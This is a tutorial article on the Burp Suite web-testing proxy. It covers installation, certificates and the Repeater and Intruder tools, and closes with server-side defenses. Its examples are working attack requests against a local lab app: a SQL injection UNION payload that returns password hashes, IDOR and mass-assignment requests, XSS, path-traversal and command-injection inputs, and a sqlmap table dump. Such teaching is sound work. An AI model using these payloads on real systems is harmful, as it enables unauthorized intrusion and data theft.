---
title: "Burp Suite: What It Is, Download and How to Use It (Guide)"
description: "Burp Suite explained: what it is, whether it's free, how to download it, and your first request. Then Repeater, Intruder, tested payloads and defenses."
image: /burp-suite-web-application-penetration-testing.webp
draft: false
date: 2027-01-01
categories:
  - web-hacking
subcategories:
  - recon
tags:
  - burp suite
  - web fuzzing
  - web hacking
  - Web Application Security
  - Web Penetration Testing
featured: true
slug: burp-suite
keyword: burp suite
ai_label: translated
---
**Burp Suite is the program that lets you see and change what your browser sends to a website.** It's the basic tool for anyone hunting for flaws in web applications. Here you'll install it, stop your first request, and learn to find SQL injection, IDOR and other bugs with test requests.

## What is Burp Suite and what is it used for?

Burp Suite is a tool for testing the security of websites, web apps and APIs. It sits **between your browser and the site**: you see every request, stop it, change it, and watch how the server responds. This kind of tool is called a **[proxy](/en/articles/proxy-server/)**. PortSwigger develops it.

![Burp Suite sits between the browser and the site](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtCcm93c2VyIHwgQnVycCBTdWl0ZSB8IFNpdGUmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgUHJpY2U6IDEwMCZxdW90OywgJnF1b3Q7MiAmZ3Q7IDMgfCBQcmljZSBjaGFuZ2VkOiAxJnF1b3Q7LCAmcXVvdDszICZndDsgMiB8IFNlcnZlciByZXNwb25zZSZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBSZXNwb25zZSB0byByZWFkIG9yIGNoYW5nZSZxdW90O11dIj4KICA8ZGVmcz4KICAgIDxtYXJrZXIgaWQ9ImFycm93IiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmZmZmZmIi8+CiAgICA8L21hcmtlcj4KICAgIDxtYXJrZXIgaWQ9ImFycm93UmVkIiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmYwMTAzIi8+CiAgICA8L21hcmtlcj4KICA8L2RlZnM+CiAgPHJlY3Qgd2lkdGg9IjU2MCIgaGVpZ2h0PSIzOTMiIGZpbGw9IiM2YjAwMDEiLz4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9Ijc1IiB4Mj0iMTAxLjMzMyIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSI3NSIgeDI9IjI4MCIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iNzUiIHgyPSI0NTguNjY3IiB5Mj0iMzgxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTE5LjUzOCIgeT0iODkiIHdpZHRoPSIxNDIuMjU2IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gUHJpY2U6IDEwMDwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjEzOCIgeDI9IjI3NiIgeTI9IjEzOCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjY4LjM1MiIgeT0iMTYyIiB3aWR0aD0iMjAxLjk2MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIFByaWNlIGNoYW5nZWQ6IDE8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjIxMSIgeDI9IjQ1NC42NjciIHkyPSIyMTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI2Ni4yMzQiIHk9IjIzNSIgd2lkdGg9IjIwNi4yIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjI1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gU2VydmVyIHJlc3BvbnNlPC90ZXh0PgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iMjg0IiB4Mj0iMjg0IiB5Mj0iMjg0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIzOC4yNjEzIiB5PSIzMDgiIHdpZHRoPSIzMDQuODExIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjMzMCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gUmVzcG9uc2UgdG8gcmVhZCBvciBjaGFuZ2U8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjM1NyIgeDI9IjEwNS4zMzMiIHkyPSIzNTciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkJyb3dzZXI8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkJ1cnAgU3VpdGU8L3RleHQ+CiAgPHJlY3QgeD0iMzc3LjMzMyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5TaXRlPC90ZXh0Pgo8L3N2Zz4K)

It matters because a site often trusts whatever comes from the browser. A field that's locked on the page isn't locked in the request. With Burp you change it and find out whether the server really checks.

| Tool | What it does |
| --- | --- |
| **Proxy** | Stops, displays and logs requests |
| **Repeater** | Resends a request you've changed by hand |
| **Intruder** | Automatically tries a list of values |
| **Decoder** | Decodes Base64, URL and other formats |
| **Comparer** | Shows the differences between two responses |
| **Sequencer** | Checks whether tokens are predictable |
| **Scanner** | Looks for vulnerabilities on its own, in the paid version |

## Is Burp Suite free? Community vs. Professional

Yes and no. The **Community Edition** is free and enough to learn and test by hand. **Professional** costs $499, the price listed on the official site on January 1, 2027. The subscription is for a single user, and there's a free trial.

| Feature | Community | Professional |
| --- | --- | --- |
| Proxy, Repeater, Decoder, Comparer | Yes | Yes |
| Intruder | Demo version | Full |
| Saving the project | No | Yes |
| Automatic scanner | No | Yes |
| Collaborator for blind flaws | No | Yes |
| Search across the whole project | No | Yes |
| Extensions | Almost all | All |

Choose Professional if you work for clients: being able to save the project and use Collaborator saves hours. There's also **Burp Suite DAST**, built for companies that scan many sites automatically.

### Burp Suite Professional license key and crack

The license key comes with the subscription or the free trial. Cracked versions on GitHub and on forums are a bad deal: passwords, cookies and client data go through Burp, and a modified program can copy them.

## Burp Suite download and installation

Download it from **portswigger.net**. You need a 64-bit system and at least 4 GB of RAM; 16 GB is better for large projects.

| System | What to do |
| --- | --- |
| Windows | Download the installer, open it and follow the steps |
| Mac | Choose Intel or Apple Silicon. The JAR file doesn't work on Apple Silicon |
| Linux | Download the installer for your machine, Intel or ARM |
| Kali Linux | Install the package `burpsuite` |

On Kali:

```bash
sudo apt update
sudo apt install burpsuite
burpsuite
```

On first launch, choose a temporary project, keep the suggested settings and click **Start Burp**.

## How to use Burp Suite: your first request

You don't need to configure anything to start: Burp has a **built-in browser**.

1. Open **Proxy → Intercept** and click **Open Browser**.
2. Go to a test site you have permission to check.
3. Switch to **Intercept on** and reload the page: the request stops in Burp.
4. Change a value and click **Forward** to send it, or **Drop** to discard it.
5. Switch back to **Intercept off** and browse normally.

Usually you'll work with interception off. Everything still lands in **Proxy → HTTP history**: use every feature of the site like a regular user, then reread the requests at your leisure.

### Set the scope before you test

The **scope** is the list of sites you're allowed to test. Right-click a request, choose **Add to scope**, then filter the history to show only those. That way you won't send an attack to an outside service by mistake, like a payment processor.

## Burp Suite certificate for Firefox and Android

You can skip the Burp Suite certificate with Burp's built-in browser. You only need it if you use another browser or a phone: without Burp's certificate, HTTPS sites show an error.

**Firefox:**

1. In the network settings, set the proxy to `127.0.0.1:8080` and check **Also use this proxy for HTTPS**.
2. With Burp open, go to `http://burpsuite` and download **CA Certificate**.
3. Search for **Certificates** in the settings, open **View Certificates → Authorities** and click **Import**.
4. Check **Trust this CA to identify websites**, then restart Firefox.

**Android:** In Burp, create a listener reachable from the network, then, in the phone's Wi-Fi settings, set your PC's IP as the proxy. Export the certificate in DER format, with the extension `.der`, and install it. From **Android 7** on, many apps don't accept user-added certificates, and some steps require a test phone with root access.

> Use a separate browser profile and remove the certificate when you're done. Anyone with the private key of your Burp install could read your traffic.

## Repeater: finding flaws by hand

Repeater is the tool you'll use most. From the history, press **Ctrl+R**, change one thing, click **Send** and compare the response. The examples come from a local test app built to be vulnerable.

### SQL injection

A quote after the number breaks the query, meaning the question the site asks the database:

```http
GET /product?id=1' HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 500 Internal Server Error

OperationalError: unrecognized token: "'"
```

The error shows the input reaches the database unchecked. With `1 ORDER BY 4--` you get a different error, so the query has three columns. Now ask for data from another table:

```http
GET /product?id=0%20UNION%20SELECT%20NULL,username,password%20FROM%20users-- HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 200 OK

admin: 5f4dcc3b5aa765d61d8327deb882cf99
```

The admin user came back with its password hash. In a real test, stop as soon as you have proof: there's no need to download every user.

### IDOR: seeing someone else's data

Alice has order 101. Change the number to 102 and keep her session:

```http
GET /api/orders/102 HTTP/1.1
Host: 127.0.0.1:8099
```

```text
{"id": 102, "owner": "bob", "total": 9}
```

The server showed Bob's order. This flaw is called **IDOR**: the site checks who you are, but not whether that object belongs to you. Always test with two accounts of your own.

### Mass assignment: becoming admin with one extra field

The page only lets you change your name. Add the role field by hand:

```http
POST /api/me HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/json

{"name":"alice","role":"admin"}
```

```text
{"name": "alice", "role": "admin"}
```

The server saved everything it received. To find field names, check other API responses: they often show them already.

### Other payloads to try in Repeater

| Flaw | What to send | What you'll see |
| --- | --- | --- |
| XSS | `<img src=x onerror=alert(1)>` | It comes back unchanged on the page and the browser runs it |
| Path traversal | `../../../../etc/hostname` | You see the file contents |
| Command injection | `127.0.0.1;id` | The server's username shows up |
| CSRF | The same request without a token | It's accepted anyway |
| Access control | The same request without the cookie | You get the data anyway |

In the URL, remember to encode spaces and symbols: select the text and press **Ctrl+U**.

## Intruder: trying a list of values

Intruder repeats the same request, changing one spot marked with `§`. Send a request to it with **Ctrl+I**.

| Attack type | How it works | When to use it |
| --- | --- | --- |
| **Sniper** | One list, one position at a time | Looking for IDs, files, parameters |
| **Battering ram** | The same value in all positions | Username repeated twice |
| **Pitchfork** | Several lists moving together | Known user and password pairs |
| **Cluster bomb** | Every combination | Short lists only, or the request count explodes |

Example: finding which users exist. The position to change is the name:

```http
POST /login HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/x-www-form-urlencoded

username=§admin§&password=x
```

In the lab a real user gets `Wrong password`, and a made-up one gets `User not found`. Watch out: here the status and length are **identical**, 200 and 14. If you sort only by length you'll see nothing, so use **Grep - Match** on the error text.

In Community, Intruder is throttled. For long lists use ffuf. And before trying passwords, check for account lockout: a few attempts can lock out real users.

## Burp Suite and sqlmap together

When something looks suspicious in Repeater, save the request to a file with **Copy to file** and pass it to sqlmap. The file keeps the cookies and headers:

```bash
sqlmap -r request.txt -p id --batch --dump -T users
```

In the lab it pulled the `users` table, but it also caused 39 errors on the server. On a production site, ask first and limit the test to the suspicious parameter.

## Collaborator: finding blind flaws

Sometimes the server runs your payload but shows nothing. **Collaborator**, only in Professional, gives you a unique address. You insert it into the request with **Insert Collaborator payload**: if the server contacts it, you have proof.

It's useful for SSRF (the server visits an address you chose), XXE and blind command injection. A plain DNS lookup isn't enough, though: it can come from an antivirus or a filter. Check who called and over which protocol.

## Burp Suite extensions to install

Find them under **Extensions → BApp Store**. These also work in Community:

| Extension | What it's for |
| --- | --- |
| **Autorize** | Replays every request as a less privileged user |
| **Param Miner** | Looks for hidden parameters |
| **JWT Editor** | Reads and edits JWT tokens |
| **Turbo Intruder** | Sends huge numbers of requests, useful for race conditions |
| **Logger++** | Logs and filters requests from all tools |

Start with Autorize: access control mistakes are common, and no scanner handles them well.

## The scanner in Burp Suite Professional

From **Dashboard → New scan**, enter the address and pick a mode. **Lightweight** runs for 15 minutes at most and is a good start. The scanner sends real data into forms: it can create orders, send emails or delete content. Exclude those pages and check every finding by hand.

## How to defend against these attacks

Blocking Burp doesn't help: it only changes the tool. What counts is what the server does.

- **Check everything on the server**: never take price, role or owner from the browser.
- **Use parameterized queries** against SQL injection, and show users generic errors.
- **Accept only the expected fields**: reject any extra field.
- **Return the same response** for a nonexistent user and a wrong password.
- **Limit login attempts** and turn on two-step verification.

In the logs, look for many 500 errors from one address, order numbers requested in sequence, and quotes or HTML tags in parameters. The program name, on the other hand, is easy to fake.

## Common Burp Suite problems

| Problem | Cause | Fix |
| --- | --- | --- |
| Site won't load | Interception is on | Press Forward or turn it off |
| Certificate error | Burp's certificate is missing | Import it under Authorities |
| No requests in history | The browser isn't using the proxy | Check address and port, or use Burp's browser |
| Port 8080 in use | Another program is using it | Change the port in the Proxy settings |
| A phone app doesn't work | It only accepts its own certificate | Use a test version of the app or a lab device |
| Burp is slow | Low memory or too much traffic | Set the scope and close unneeded tabs |

## What is better than Burp Suite? The alternatives

Nothing is better for everyone: it depends on what you need.

| Program | Choose it if |
| --- | --- |
| Burp Suite Community | You want to learn manual testing, with plenty of guides available |
| Burp Suite Professional | You test for a living |
| OWASP ZAP | You want a free, open-source scanner |
| Caido | You want a newer, lighter proxy |

For beginners, the best advice is Burp Community: labs and guides almost always use it. ZAP is the right choice when you need a scanner without spending money.

## Learn Burp Suite: Academy and certification

The free [Web Security Academy](https://portswigger.net/web-security) from PortSwigger, the makers of Burp Suite, has hands-on labs in the browser. Start with SQL injection, access control and XSS: Proxy and Repeater are all you need.

The certification is called **Burp Suite Certified Practitioner (BSCP)**. It's valid for five years, and the exam requires an active Professional subscription.

## Frequently asked questions

**Is using Burp Suite legal?** Yes. Using it on someone else's sites without written permission is a crime in most countries. For practice, use the free labs.

**Is Burp Suite a vulnerability scanner?** Yes, but only in the Professional edition. With Community, you find flaws by hand.

**Is Burp Suite still used?** Yes, it's one of the most widely used tools for testing web applications, and it's updated often.

**What are the disadvantages of Burp Suite?** Community can't save projects, Professional costs money, and neither understands the logic of your site on its own.

**Does Burp Suite work online?** No, it's a program you install on your computer.

## Sources

- [PortSwigger: Burp Suite editions and pricing](https://portswigger.net/burp/pro)
- [PortSwigger Docs: installing Burp Suite](https://portswigger.net/burp/documentation/desktop/getting-started/system-requirements)
- [PortSwigger Docs: proxy certificate](https://portswigger.net/burp/documentation/desktop/external-browser-config/certificate)
